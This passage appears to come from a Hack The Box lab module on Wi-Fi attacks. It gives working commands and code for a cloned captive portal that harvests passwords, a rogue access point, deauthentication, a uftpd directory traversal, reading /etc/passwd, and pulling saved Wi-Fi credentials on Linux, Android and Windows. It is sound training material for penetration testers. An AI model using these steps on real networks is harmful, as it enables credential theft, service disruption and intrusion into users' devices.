Now, we need to set up an `.htaccess` file inside `/var/www/html/` as usual. This file is responsible for prompting users to sign in to our network.

```conf
RewriteEngine on
RewriteCond %{REQUEST_FILENAME} !-d
RewriteCond %{REQUEST_FILENAME} !-f
RewriteRule . index.html [L]
```

Finally, we should restart the Apache service to apply the changes.

```shell
sudo service apache2 restart
```

---

### 2. Creating our Captive Portal


To appear legitimate, we should clone the target network's captive portal. We can easily accomplish this using [HTTrack](https://www.httrack.com/). After reconnecting to the target network, we can run the following command to start cloning the target captive portal.

```shell
httrack http://captive.htb.local
```

If everything goes as planned, we should have at least a static copy of the target portal in the folder named `captive.htb.local`. As with any portal, even beyond our example, we will need to modify the files to make our captive portal functional.

For example, if we want to understand how this portal operates organically, we can use the cat command or open the `index.html` file in our preferred text editor. The key focus is identifying the `form elements` and the specific values passed in the HTTP request from the client to the server.


```html
<form action="received.php" method="POST" class="centered-form">
	    <img src="logo-htb.svg"></img>
  		<div class="content-title spacing">Welcome to HTB-Guest, please sign in using your Domain Credentials</div>
  		<div class="input spacing">
        	<input class="inputbox2" name="username" type="text" placeholder="Username" required />
    	</div>
    	<div class="input spacing">
        	<input class="inputbox2" name="password" type="password" placeholder="Password" required />
    	</div>
    	<div class="input spacing">
    		<input class="submit-button" type="submit" name="submit" value="Sign In">
    	</div>
 </form>
```

Next, we need to modify the index.html file to update the form's action attribute.

We replace:

```html
<form action="http://captive.htb.local/received.php" method="POST" class="centered-form">
```

With:

```html
<form action="/received.php" method="POST" class="centered-form">
```

This change ensures that the form submission is directed to received.php of the local server rather than an absolute URL.

If we notice a watermark like the following at the end of `index.html`, we should remove it to make the cloned page look more legitimate.:

```html
<!-- Mirrored from captive.htb.local/ by HTTrack Website Copier/3.x [XR&CO'2014], Sun, 16 Mar 2025 19:01:49 GMT -->
```

Subsequently, we create a PHP script named `received.php` to capture the submitted username and password. 

```php
<?php
if(isset($_POST['submit'])) {
    $username = $_POST['username'];
    $password = $_POST['password'];

    $data = $username . ' ' . $password . "\r\n";
    $ret = file_put_contents('passes.lst', $data, FILE_APPEND | LOCK_EX);
    if($ret === false) {
        die('An error has occurred');
    }
    else {
        echo "Thank you for signing in. You will be redirected shortly!";
    }
}
else {
   die('No post data to process');
}
?>
```

Following the creation of this file, we should also create the corresponding `passes.lst`. We can do this using our preferred text editor or the echo command.

```shell
sudo sh -c 'echo "" >> /var/www/html/passes.lst'
```
Once we have finalized all our files, we copy them to `/var/www/html` to be hosted by Apache2. 

```shell
sudo cp * /var/www/html
```

Finally, we run the following command to set the correct ownership permissions:

```shell
sudo chown -R www-data:www-data /var/www/html/*
```

Afterwards, we can visit `localhost` in a browser to verify that everything is working correctly.

![Browser showing Hack The Box login page for HTB-Guest, prompts for username and password.](images/module-299-038.png)



Optionally, if we want to prompt Android users to sign in to our rogue network, we need to ensure that Captive Portal detection functionality is included. If it is not already present in our cloned captive portal, we must add the necessary Captive Portal detection API settings to both our index.html file and our dnsmasq configuration.

```html
<head>
  <title> HTB-Guest Login </title>
  <link rel="stylesheet" href="index.css">
  
        <script type="text/javascript">
        function startCaptivePortalDetection() {
        var image = new Image();
                image.onerror = function () {
                window.location.href = "http://192.168.0.1";
            };
                image.src = "http://clients3.google.com/generate_204";
        }
        setTimeout(startCaptivePortalDetection, 60000);
        </script>
</head>
```
Most modern Android devices attempt to connect to `connectivitycheck.gstatic.com/generate_204` when joining a public wireless network. If this check fails, they look for a specific JavaScript snippet to detect a captive portal, prompting users to sign in.

---

### 3. Configure the Routing

The next step is to configure routing by setting up the DNS and DHCP servers for the fake access point. These services will assign IP addresses to connected clients and handle their network requests, ensuring seamless connectivity that mimics the legitimate access point.

To configure the routing correctly, we need to follow these steps:

- `Set up DNS and DHCP for the fake network` : Configure DNS and DHCP services for the rogue access point, ensuring clients receive valid IP addresses and can resolve domain names.
- `Assign a valid IP address to the wireless interface` : Configure the wireless interface hosting the fake access point (e.g., wlan1) with a proper IP address to ensure proper routing.

We can use dnsmasq to configure DNS and DHCP for the wlan1 interface. To get started, we need to create a dns.conf file with the following contents:

```config
interface=wlan1
dhcp-range=192.168.0.2,192.168.0.254,255.255.255.0,10h
dhcp-option=3,192.168.0.1
dhcp-option=6,192.168.0.1
server=8.8.4.4
server=8.8.8.8
listen-address=127.0.0.1
address=/#/192.168.0.1
log-dhcp
log-queries
```


In the above config file, we specify many parameters. These parameters can be broken down like the following:

| Item | Description |
| ----------- | ----------- |
| `Interface` | The interface which we will be hosting the access point on. |
| `dhcp-range` | This specifies that the DHCP server will provide IP addresses to connected clients starting from 192.168.0.2 up to 192.168.0.254, and each client will receive a lease for 10 hours. Once the lease time expires, the client will need to request a new IP address. |
| `DHCP option 3` |  This option specifies the default gateway for the DHCP clients. In this case, dhcp-option=3,192.168.0.1 tells the clients to use 192.168.0.1 as their gateway, which will be the IP address of the fake access point (wlan1). |
| `DHCP option 6` | This option specifies the DNS server that the DHCP clients should use. By setting dhcp-option=6,192.168.0.1, the clients are directed to use the IP address of the fake AP (192.168.0.1) as their DNS server, instead of any DNS servers provided by the legitimate gateway or the target network. This ensures that DNS queries are handled by the attacker's fake AP, which can be used to intercept, manipulate, or redirect DNS requests. |
| `server` | This line tells dnsmasq to forward any DNS queries from the connected clients to the public DNS server at 8.8.4.4 & 8.8.8.8.  |
| `listen-address` | The listen-address option in the dnsmasq configuration file specifies the IP address on which dnsmasq will listen for incoming DNS requests. |
| `address` | This line would make dnsmasq return the IP address 192.168.0.1 when clients try to resolve any domain. The # symbol is a wildcard that matches any domain. |
| `log-dhcp` | The log-dhcp option in dnsmasq enables logging of DHCP (Dynamic Host Configuration Protocol) activity. When this option is activated, dnsmasq will log each DHCP event, such as IP address assignments, leases, and client interactions with the DHCP server. |
| `log-queries` | The log-queries option in dnsmasq enables logging of all DNS queries made by clients. When this option is activated, dnsmasq will log each DNS request it receives, along with details such as the queried domain, the source IP address of the client, and the response sent back. |

To start the DNS server with our configuration, we first stop any running dnsmasq service to avoid conflicts by using the command shown below:

```shell
service dnsmasq stop
```
Next, we execute the DNS configuration file and start the DNS server on port 53 using `dnsmasq`:

```shell
sudo dnsmasq -C dns.conf -d

dnsmasq: started, version 2.90 cachesize 150
dnsmasq: compile time options: IPv6 GNU-getopt DBus no-UBus i18n IDN2 DHCP DHCPv6 no-Lua TFTP conntrack ipset no-nftset auth cryptohash DNSSEC loop-detect inotify dumpfile
dnsmasq-dhcp: DHCP, IP range 192.168.0.2 -- 192.168.0.254, lease time 10h
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: reading /etc/resolv.conf
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: using nameserver 127.0.0.53#53
dnsmasq: read /etc/hosts - 7 names
```

Then, we need to configure the valid IP address for the interface that will host the fake access point (`wlan1`).

```shell
sudo ifconfig wlan1 192.168.0.1/24
ifconfig wlan1

wlan1: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 192.168.0.1  netmask 255.255.255.0  broadcast 192.168.0.255
        ether 02:00:00:00:03:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Additionally, we must ensure that IP forwarding is enabled on the machine to allow proper routing of traffic between the fake access point and the internet. We can do this by running:

```shell
sudo sh -c 'echo 1 > /proc/sys/net/ipv4/ip_forward'
```

---

### 4. Setting up our Access Point

To set up our rogue access point, we use the following configuration file and save it as hostapd.conf:

```conf
interface=wlan1
driver=nl80211
ssid=HTB-Guest
hw_mode=g
channel=1
auth_algs=1
bssid=6A:48:AC:B4:EF:05
```

When the configuration file is ready, we launch the rogue access point using hostapd:

```shell
hostapd hostapd.conf 

rfkill: Cannot open RFKILL control device
wlan0: interface state UNINITIALIZED->ENABLED
wlan0: AP-ENABLED 
```

---

### 5. Denying Service

Initially, we can wait for clients to connect to our rogue access point (AP) naturally. However, if no connections occur after a reasonable amount of time, we can forcefully encourage clients to connect by performing a deauthentication attack against the legitimate AP. This attack disconnects clients from the legitimate network, making them more likely to connect to our rogue AP.

Our first task is to enable monitor mode on the wlan0 interface using airmon-ng. This will put wlan0 into monitor mode, typically renaming it to wlan0mon.

```shell
airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    178 avahi-daemon
    194 wpa_supplicant
    198 avahi-daemon
    205 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
ai		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
rphy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
```

Once the interface is in monitor mode, we use airodump-ng to scan for nearby access points and identify our target AP's BSSID:

```shell
airodump-ng wlan0mon -c 1

 CH  1 ][ Elapsed: 12 s ][ 2025-03-16 19:07 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
 
 6A:48:AC:B4:EF:05  -28 100      127        0    0   1   54   OPN              HTB-Guest
 D4:C1:8B:79:AD:45  -28   0      127       54    1   1   54   OPN              HTB-Guest                                

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 D4:C1:8B:79:AD:45  91:29:2c:20:e7:10  -29   54 - 9      0       12
 D4:C1:8B:79:AD:45  74:b9:59:2e:e6:66  -29    1 -11      0       12
 D4:C1:8B:79:AD:45  9f:03:1f:4f:95:73  -29    1 - 5      0       13 
```
From the output, we can confirm that all clients are connected to the legitimate access point (AP) with the BSSID D4:C1:8B:79:AD:45. To execute a deauthentication attack, we can use aireplay-ng:

```shell
aireplay-ng --deauth 5 -a D4:C1:8B:79:AD:45 wlan0mon

19:17:02  Sending DeAuth (code 7) to broadcast -- BSSID: [D4:C1:8B:79:AD:45]
19:17:02  Sending DeAuth (code 7) to broadcast -- BSSID: [D4:C1:8B:79:AD:45]
19:17:03  Sending DeAuth (code 7) to broadcast -- BSSID: [D4:C1:8B:79:AD:45]
```

---

### 6. Harvest and Validate Credentials

After a client successfully connects to our rogue AP, they will be redirected to our hostile captive portal.

If the client enters their password, the credentials will be captured and saved in the `passes.lst` file.

```shell
cat /var/www/html/passes.lst 

<SNIP>
```

We can use the obtained credentials to log in to the captive portal of the target Wi-Fi network.

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b> Note:</b> In the lab environment, after connecting to the <b>HTB-Guest</b> Wi-Fi network and signing into the captive portal, you will be redirected to <b>index.html</b> page. You will need to wait for <b>1-2 minutes</b> before performing a hard refresh <b>(Ctrl+Shift+R)</b> to successfully log in. Due to firewall configurations, there is a delay in authenticating the user based on their IP address.
</div>


# Client Hijacking through Vulnerable Service

---

We can hijack client devices by identifying and exploiting vulnerabilities in the services they are running. If a client has a vulnerable service that allows code execution or directory traversal, we can leverage it to gain access to the device and extract stored credentials.


![Notification: Connected to Wi-Fi 'HTB-Guest' on desktop with abstract green and blue design.](images/module-299-039.png)

---

## Reconnaissance

Once connected to the Wi-Fi network, we can use nmap to scan the network and identify all active clients.

```shell
sudo nmap -v -n -sn  192.168.0.1/24  | awk '/is up/ {print up}; {gsub (/\(|\)/,""); up = $NF}'

192.168.0.1
192.168.0.60
192.168.0.61
192.168.0.59
```

Next, we need to scan for open ports on the connected clients. This can help identify running services and potential attack vectors.

```shell
nmap 192.168.0.60,61,59

Starting Nmap 7.80 ( https://nmap.org ) at 2025-03-20 11:42 UTC

Nmap scan report for Attica (192.168.0.59)
Host is up (0.0000050s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
MAC Address: 02:00:00:00:04:00 (Unknown)

Nmap scan report for Client2 (192.168.0.60)
Host is up (0.000032s latency).
Not shown: 998 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
2121/tcp open  ccproxy-ftp
MAC Address: 02:00:00:00:03:00 (Unknown)

Nmap scan report for Client1 (192.168.0.61)
Host is up (0.000032s latency).
Not shown: 999 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
MAC Address: 02:00:00:00:02:00 (Unknown)
```

From the scan results above, we can see that one of the client devices has port `2121` open. We can use nmap again to perform a more detailed scan and determine the service version running on this port.


```shell
nmap -T4 -sC -sV 192.168.0.60 -Pn -p2121

Starting Nmap 7.80 ( https://nmap.org ) at 2025-03-20 11:47 UTC
Nmap scan report for Client2 (192.168.0.60)
Host is up (0.00042s latency).

PORT     STATE SERVICE VERSION
2121/tcp open  ftp
| fingerprint-strings: 
|   GenericLines, NULL, SMBProgNeg: 
|     220 uftpd (2.8) ready.
|   Help: 
|     220 uftpd (2.8) ready.
|     214-The following commands are recognized.
|     ABOR DELE USER PASS SYST TYPE PORT EPRT RETR MKD RMD REST MDTM PASV
|     EPSV QUIT LIST NLST MLST MLSD CLNT OPTS PWD STOR CWD CDUP SIZE NOOP
|     HELP FEAT
|     Help OK.
|   SSLSessionReq: 
|     220 uftpd (2.8) ready.
|     command '
|_    recognized by server.
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
```


- `-sC` → Performs a script scan
- `-sV` → Performs a version scan
- `-Pn` → Disables host discovery (treats all hosts as online)
- `-T4` → Increases scan speed
- `-p2121` → Scans for the port 2121

The Nmap scan reveals that the service running on port 2121 is uftpd 2.8, and anonymous login is enabled. A quick Google search indicates that this version is vulnerable to a [directory traversal attack](https://www.exploit-db.com/exploits/51000), which could allow us to read any file on the client device.

---

## Performing the Attack

To exploit this vulnerability, we can connect to the client on port 2121 using nc:

```shell
nc 192.168.0.60 2121

220 uftpd (2.8) ready.
```

Next, we enter the following command, where `192.168.0.56` is our attacker's IP. The IP is formatted with commas (,) instead of dots (.), and 1,1002 represents the port number (calculated as 1*256 + 1002 = 1258):

```shell
PORT 192,168,0,56,1,1002

200 PORT command successful.
```

We start a netcat listener on port `1258` using the following command:


```shell
nc -nvlp 1258

Listening on 0.0.0.0 1258
```

Finally, in the uftpd session, we enter the following command to read the /etc/passwd file:

```shell
RETR ../../../etc/passwd

150 Data connection opened; transfer starting.
226 Transfer complete.
```

Looking back at our netcat listener, we should see the output of the /etc/passwd file from the client device.

```shell
Connection received on 192.168.0.60 58390
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:102:105::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:103:106:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
syslog:x:104:111::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
ubuntu:x:1000:1000::/home/ubuntu:/bin/bash
tcpdump:x:106:113::/nonexistent:/usr/sbin/nologin
sshd:x:107:65534::/run/sshd:/usr/sbin/nologin
srvadm:x:1001:1001::/home/srvadm:/bin/sh
```

---

## Retrieving Wi-Fi Credentials of all Connected Networks

When we compromise a client device, we can attempt to extract and retrieve the saved Wi-Fi credentials stored on the system. This could provide access to additional networks, including enterprise Wi-Fi environments.

---

### Retrieving Wi-Fi Credentials from Linux

To retrieve all saved Wi-Fi credentials for connected networks, we can check the `/etc/NetworkManager/system-connections/` directory. This folder contains configuration files named after each SSID in the format `SSID.nmconnection`.

For example, examining a file named `HTB-Corp.nmconnection` reveals the stored network details:

```shell
cat /etc/NetworkManager/system-connections/HTB-Corp.nmconnection 

[connection]
id=HTB-Corp
uuid=g3bb5011-1234-1gbd-a291-b6a154eafb26
type=wifi
interface-name=wlan0

[wifi]
mode=infrastructure
ssid=HTB-Corp

[wifi-security]
auth-alg=open
key-mgmt=wpa-eap

[802-1x]
eap=peap;
identity=HTB\Sentinal
password=<SNIP>
phase2-auth=mschapv2
```

Here, we can see the network’s authentication method, identity, and password (stored in plaintext).

---

### Retrieving Wi-Fi Credentials from Android

If we gain a session on an Android device, we may be able to retrieve the saved Wi-Fi password. However, this depends on several factors, including the device manufacturer, Android version, and whether the device is [rooted](https://en.wikipedia.org/wiki/Rooting_(Android)).

Once we establish a Meterpreter session, we can attempt to access the stored Wi-Fi credentials. Once inside the shell, we can read the `wpa_supplicant.conf` file inside `/data/misc/wifi/`, which stores Wi-Fi credentials on many Android devices:


```shell
run

[*] Started reverse TCP handler on 192.168.0.1:4041 
[*] Sending stage (78189 bytes) to 192.168.0.18
[*] Meterpreter session 1 opened (192.168.0.1:4041 -> 192.168.0.18:40258) at xxxx-xx-xx xx:xx:xx -0400

meterpreter > shell
Process 1 created.
Channel 1 created.

cat /data/misc/wifi/wpa_supplicant.conf

ssid="HTB-Corporate-Wireless"
key_mgmt=WPA-EAP
eap=PEAP
identity="user-5645465"
password="a8wd4a798w4d84aw98d49a8w4d98aw4d984aw89d4awd"
phase1="peapver=0"
phase2="auth=MSCHAPV2"
```

Some Android devices, such as Samsung Galaxy phones, encrypt the [wpa_supplicant.conf](https://android.stackexchange.com/questions/95923/decrypting-wpa-supplicant-conf-on-samsung-galaxy-mobiles) file, making it more difficult to retrieve stored Wi-Fi credentials. However, many other manufacturers store this file in plain text, allowing for easier extraction.

Different Android versions and manufacturers store Wi-Fi credentials in various locations, including:

Plaintext Storage (Older Devices & Some Vendors):

- `/data/misc/wifi/wpa_supplicant.conf`
- `/data/wifi/bcm_supp.conf`

XML-Based Storage (Newer Devices):

- `/data/misc/wifi/WifiConfigStore.xml`
- `/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml`

When targeting an Android device for Wi-Fi credential extraction, identifying the specific storage method used by the manufacturer is crucial


---

### Retrieving the WPA Personal Credentials from Windows

Whenever we connect to a Wi-Fi network and enter the password, Windows automatically creates a WLAN profile for that network. These profiles are stored on the system along with other configuration details. We can retrieve saved WLAN profiles, including their passwords, using the Windows Command Prompt.

Even if we are currently offline or connected to a different network, we can still uncover previously connected Wi-Fi networks and their passwords. To do this, follow these steps:

Open Command Prompt as Administrator

- Press `Win + R`, type `cmd`, and press `Ctrl + Shift + Enter` to run it as an administrator.

Run the following command to display all stored Wi-Fi profiles on the system:

```shell
C:\htb> netsh wlan show profile

Profiles on interface Wi-Fi:

Group policy profiles (read only)
---------------------------------
    <None>

User profiles
-------------
    All User Profile     : HTB-Internal

```

This will list all Wi-Fi networks that were previously connected to the computer.

To reveal the saved password for a specific Wi-Fi network (e.g., HTB-Internal), use:

```shell
C:\htb> netsh wlan show profile HTB-Internal key=clear

Profile information
-------------------
    Version                : 1
    Type                   : Wireless LAN
    Name                   : HTB-Internal
    Control options        :
        Connection mode    : Connect automatically
        Network broadcast  : Connect only if this network is broadcasting
        AutoSwitch         : Do not switch to other networks
        MAC Randomization  : Disabled

Connectivity settings
---------------------
    Number of SSIDs        : 1
    SSID name              : "HTB-Internal"
    Network type           : Infrastructure
    Radio type             : [ Any Radio Type ]
    Vendor extension          : Not present

Security settings
-----------------
    Authentication         : WPA2-Personal
    Cipher                 : CCMP
    Authentication         : WPA2-Personal
    Cipher                 : GCMP
    Security key           : Present
    Key Content            : P@ssw0rd123

Cost settings
-------------
    Cost                   : Unrestricted
    Congested              : No
    Approaching Data Limit : No
    Over Data Limit        : No
    Roaming                : No
    Cost Source            : Default
```

Look for the Key Content field under the Security settings section, which will display the saved Wi-Fi password. This method works even when the target network is not currently in use, making it an effective way to recover stored Wi-Fi credentials.

---

### Retrieving the WPA Enterprise Credentials from Windows

WPA2-Enterprise credentials are encrypted using SYSTEM DPAPI (Data Protection API) keys, meaning only the SYSTEM user can decrypt them. To retrieve these credentials, we need local administrator privileges. This blog post provides a detailed breakdown of the credential recovery process, along with a proof-of-concept (PoC) script to extract plaintext WPA2-Enterprise credentials from a compromised Windows machine : [Recovering Plaintext Domain Credentials from WPA2-Enterprise](https://0x00-0x00.github.io/research/2018/11/06/Recovering-Plaintext-Domain-Credentials-From-WPA2-Enterprise-on-a-compromised-host.html)


When a user logs in to a WPA2-Enterprise network, the encryption process follows these steps:

1. `Authentication`: The AP confirms the login credentials provided by the user.
2. `First Encryption` (User-Level DPAPI Key): The user's domain password is encrypted using DPAPI with the current user's encryption key.
3. `Second Encryption` (SYSTEM-Level DPAPI Key): The username and domain name are encrypted using DPAPI with the SYSTEM encryption key. The previously encrypted password from Step 2 is also included in this encryption.
4. `Storage`: The encrypted credentials are stored in the HKCU (HKEY_CURRENT_USER) registry hive.

To extract and decrypt WPA2-Enterprise credentials:

1. `Extract Encrypted Data`: Retrieve the encrypted credentials from the HKCU registry hive.
2. `SYSTEM Decryption`: Escalate privileges to SYSTEM and decrypt the first layer, revealing the Domain Name and Username.
3. `Revert to User Context`: Use RevertToSelf() to switch back to the original user context.
4. `Final Decryption`: Decrypt the password using the current user's DPAPI key to obtain it in plaintext.

The function required to decrypt this data at the user level is the [ProtectedData.Unprotect()](https://learn.microsoft.com/en-us/dotnet/api/system.security.cryptography.protecteddata.unprotect?view=netframework-4.7.2) method from the .NET API:

We can use the PoC PowerShell script provided in that [blog](https://0x00-0x00.github.io/research/2018/11/06/Recovering-Plaintext-Domain-Credentials-From-WPA2-Enterprise-on-a-compromised-host.html) to recover the plaintext credentials.

```powershell
PS C:\htb> .\Get-WPAEnterprisePasword.ps1
```

```powershell
PS C:\htb> Get-WlanEnterprisePassword

Username: user-456545
Password: SuperS3cure1234$
```

We can also utilize tools available at the following link to achieve the same result: 

- [EnterpriseWifiPasswordRecover](https://github.com/ash47/EnterpriseWifiPasswordRecover)
- [DonPAPI](https://github.com/login-securite/DonPAPI/)

We can use the obtained credentials to bypass the Wi-Fi captive portal if the user associated with the credentials is already signed in. Additionally, if we retrieve credentials for an enterprise Wi-Fi network, we can use them to authenticate and gain access to the network.


# Client Hijacking through Interception

---

Ultimately, the same techniques used to bypass captive portals can be applied here, but the primary objective is to gain access to the WPA-Enterprise network. Enterprise Wi-Fi credentials are generally transmitted in one of two ways::

1. `Static Credentials` – The username and password remain the same for every login. Once obtained, they can be used repeatedly.
2. `Dynamic Credentials` – These credentials are session-based and temporary. In this case, we need to capture the actual password to maintain persistent access.

To pivot effectively, we must understand how authentication credentials are transferred and leverage this knowledge accordingly.

If the identity is only temporary, our access to the enterprise network will be short-lived unless we can capture the client’s actual password. This means we would need to intercept the authentication process each time a new session is established.

However, if the identity is static, we don't need to worry about session expiration, as the credentials will remain valid for future logins.

---

### Preparing to Intercept

To intercept the authentication process between the client and the captive portal server, we can use traditional sniffing techniques if the network is `Open` and the captive portal relies on HTTP. However, if the network uses [Opportunistic Wireless Encryption (OWE)](https://en.wikipedia.org/wiki/Opportunistic_Wireless_Encryption) with HTTPS, we may need to explore alternative approaches, such as employing a reverse shell for credential dumping.

It's important to note that many modern clients are resistant to SSL stripping, making it less effective in some cases. For this section, we will use an example network where communications between the captive portal server and the client are `Open` and `HTTP-based`. While these steps can also be replicated using SSL stripping or SSL Interception, our focus here will be on direct interception.

We begin by enabling monitor mode on our wireless interface. This will allow us to capture network traffic, including any credentials transmitted during the authentication process.


```shell
sudo airmon-ng start wlan0

PHY	Interface	Driver		Chipset

phy0	wlan0		rt2800usb	Ralink Technology, Corp. RT2870/RT3070
		(mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
		(mac80211 station mode vif disabled for [phy0]wlan0)
```

Once we have identified a target access point with the open network, we should start sniffing network traffic and save the captured packets into a capture file for further analysis.

```shell
sudo airodump-ng -c 1 --bssid 6A:48:AC:B4:EF:06 wlan0mon -w credcap

CH  1 ][ Elapsed: 30 s ][ 1234-56-78 12:34 

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

6A:48:AC:B4:EF:06  -18   0      239      130   11   1   54   OPN              HTB-Guest     

BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

6A:48:AC:B4:EF:06  6F:81:E0:9B:45:26  -54   54 - 6e    25      820
6A:48:AC:B4:EF:06  4D:EA:F7:C0:31:8D  -15   54 - 6e    25      820
6A:48:AC:B4:EF:06  3B:2C:55:04:29:9E  -64   54 - 6e    25      820
6A:48:AC:B4:EF:06  C6:7A:8F:ED:19:7C  -48   54 - 6e    25      820
6A:48:AC:B4:EF:06  86:ED:DC:FE:99:53  -53   54 - 6e    25      820
```

Next, we should open our capture file in Wireshark in a separate terminal to analyze the intercepted network traffic.

```shell
sudo -E wireshark credcap-01.cap
```

At this stage, we can apply the appropriate filter in Wireshark to capture credentials in transit, whether they are being sent from the client to the captive portal or from the captive portal to the client.


`(http.request.method == "POST" && ip.dst == 192.168.0.1) or (http.request.method == "GET" && ip.dst == 192.168.0.1)`

`(http.request.method == "POST" && ip.dst == 192.168.0.16) or (http.request.method == "GET" && ip.dst == 192.168.0.16)`


Our next step is to analyze the captured traffic and determine the nature of the authentication transfer. Understanding whether the credentials are being transmitted in plaintext or encrypted, and whether they are static or dynamically generated, will help us refine our approach for gaining access to the network.

### 1. Same Authentication for Open and Enterprise

Suppose the credentials that the client utilized were identical for the captive portal server's authentication and the WPA-Enterprise servers authentication. This would make things very easy to pivot into the enterprise network as we could simply re-use these credentials. This would look like the following.

We capture the authentication details being sent to the captive portal server.

![HTML form data showing username 'admin', password 'Password1234', and submit action 'Sign In'.](images/module-299-042.png)


Once we extract the credentials from the intercepted traffic, we validate whether they match those used for enterprise authentication. We connect to the public Wi-Fi network and navigate to the captive portal’s login page. Using the captured credentials, we attempt to sign in and gain access.

![Login screen for Hack The Box, prompts for username and password to access HTB-Guest.](images/module-299-041.png)
![Message: Thank you for signing in! Please connect to HTB-Corporate-Wifi with the same credentials.](images/module-299-040.png)


If successful, this method allows seamless access without needing to crack additional authentication mechanisms.

In many cases, the credentials used for the captive portal may also grant access to the WPA-Enterprise network. This is especially common in Active Directory (AD) environments or setups where users reuse the same credentials across multiple applications.If the same credentials are valid for both networks, we can leverage them to connect directly to the WPA-Enterprise network. To do this, we can create a custom `wpa_supplicant` configuration file and use it to authenticate seamlessly.

```wpa_supplicant
network={
    ssid="HTB-Corporate-Wifi"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="User"
    password="Password1234"
    phase2="auth=MSCHAPV2"
}
```

Then, we can use this configuration to connect to the Wi-Fi network.

```shell
sudo wpa_supplicant -c wpa_supplicant.conf -i wlan0
```

After connecting, we can obtain an IP address by using the dhclient utility. This will assign an IP from the network's DHCP server, completing the connection setup. However, if we have a previously assigned DHCP IP address from a different connection, we'll need to release it first. Run the following command to remove the existing IP address:

```shell
sudo dhclient wlan0 -r

Killed old client process
```

We can now run the dhclient command. This will assign an IP from the network's DHCP server, completing the connection setup.

```shell
sudo dhclient wlan0
```

```shell
ifconfig wlan0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.2.7  netmask 255.255.255.0  broadcast 192.168.2.255
        ether f6:65:bc:77:c9:21  txqueuelen 1000  (Ethernet)
        RX packets 7  bytes 1217 (1.2 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 14  bytes 3186 (3.1 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Alternatively, we could connect to the Wi-Fi network using the system’s GUI. 

![Wi-Fi network authentication required for HTB-Corporate-Wifi. Options for WPA & WPA2 Enterprise, Protected EAP (PEAP), username, and password entry.](images/module-299-044.png)


---


### 2. Different Authentication for Open and Enterprise

In some environments, the credentials captured from the captive portal do not directly grant access to the WPA-Enterprise network. Instead, they serve only to retrieve the actual enterprise wireless credentials. This additional layer of authentication is implemented as a security measure to add complexity and prevent direct reuse of the same credentials across different network access points.

![Message: Thank you for signing in! Connect to HTB-Corporate-Wifi. Username: Admin, Password: [redacted].](images/module-299-043.png)

Once we have retrieved the actual WPA-Enterprise credentials, we can use them to authenticate and connect to the enterprise network successfully.

```wpa_supplicant
network={
    ssid="HTB-Corporate-Wifi"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="User"
    password="aawd98u1j23pojoijawd90123jpo89a7uys9dp2"
    phase2="auth=MSCHAPV2"
}
```

```shell
sudo wpa_supplicant -c wpa_supplicant.conf -i wlan0
```

After connecting, we can obtain an IP address by using the dhclient utility. This will assign an IP from the network's DHCP server, completing the connection setup. However, if we have a previously assigned DHCP IP address from a different connection, we'll need to release it first. Run the following command to remove the existing IP address:

```shell
sudo dhclient wlan0 -r

Killed old client process
```

